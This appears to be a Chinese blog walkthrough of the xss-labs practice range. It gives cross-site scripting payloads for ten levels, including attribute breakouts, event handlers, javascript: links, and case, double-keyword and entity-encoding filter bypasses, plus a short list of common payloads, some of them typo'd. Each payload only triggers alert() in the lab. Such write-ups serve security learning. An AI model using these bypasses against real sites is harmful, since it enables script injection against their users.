---
title: xss跨站绕过
date: 2026-12-05 21:15:00
categories:
  - Web安全
tags:
  - xss
  - 靶场
description: XSS靶场演练
---

靶场源码地址：[https://github.com/do0dl3/xss-labs](https://github.com/do0dl3/xss-labs)
靶场地址：[https://xss.xiejiahe.com/](https://xss.xiejiahe.com/)

1、无任何过滤

```plain
<script>alert()</script>
```

![](/images/20261205-213043.png)

2、实体化 输入框没有

```plain
"> <script>alert()</script> <"
```

![](/images/20261205-213212.png)

将js语句写入输入框，会发现<>被实体化

![](/images/20261205-213610.png)

但是下面会发现标签里并没有被实体化，那么就可以写一个闭合语句即可

3、全部实体化 利用标签事件 单引号闭合

```plain
' onclick=alert() '
```

```plain
' onfocus=alert() '
```

 ![](/images/20261205-213939.png)

可以发现标签也被实体化，那么可以使用单引号闭合

4、全部实体化 利用标签事件 双引号闭合

```plain
" onclick=alert() "
```

```plain
" onfocus=alert() "
```

5、事件关键字过滤 利用其他标签调用 双引号闭合

```plain
"> <a href=javascript:alert()>xxx</a> <"
```

 标签事件也失效了

![](/images/20261205-214845.png)

原来是onclick被过滤成o_nclick了

需要使用a标签的JavaScript伪协议实现href属性支持\*\*`javascript:`\*\*伪协议，后面的代码会被当成JavaScript来执行。注意这里还需要闭合input标签。

点击xxx即可过关。

列举一些常用的xss语句：

```plain
<script>alert(1)</script>
<img src=ganyu οnerrοr=alert(1)>
<svg οnlοad=alert(1)>
<a herf=javascript:alert(1)>
<iframe src="javascript:alert(1)"></iframe>
```

6、利用大小写未正则匹配

```plain
"> <sCript>alert()</sCript> <"
```

![](/images/20261205-215700.png)

把href属性给过滤了。查看了一下源码，src、data、on都被过滤了。但是大小写没有过滤，可通过大小写进行绕过

7、利用双写绕过匹配

```plain
"> <a hrehreff=javascript:alert()>x</a> <"
```

![](/images/20261205-215928.png)

script和href等关键字直接被过滤为空，并且没有进行反复过滤，并且没有将过滤内容替换为值，那么双写绕过

8、利用Unicode编码

```plain
&#x006a&#x0061&#x0076&#x0061&#x0073&#x0063&#x0072&#x0069&#x0070&#x0074&#x003a&#x0061&#x006c&#x0065&#x0072&#x0074&#x0028&#x0029
```

9、利用Unicode编码（内容检测）

```plain
&#x006a&#x0061&#x0076&#x0061&#x0073&#x0063&#x0072&#x0069&#x0070&#x0074&#x003a&#x0061&#x006c&#x0065&#x0072&#x0074&#x0028&#x0029;('http://')
```

10、隐藏属性触发闭合

```plain
<script>alert('xss')</script>&t_sort=" type="text" onclick="alert('xss')
```

额...累了，告一段落

后续看[https://www.cnblogs.com/L00kback/p/17552275.html](https://www.cnblogs.com/L00kback/p/17552275.html)
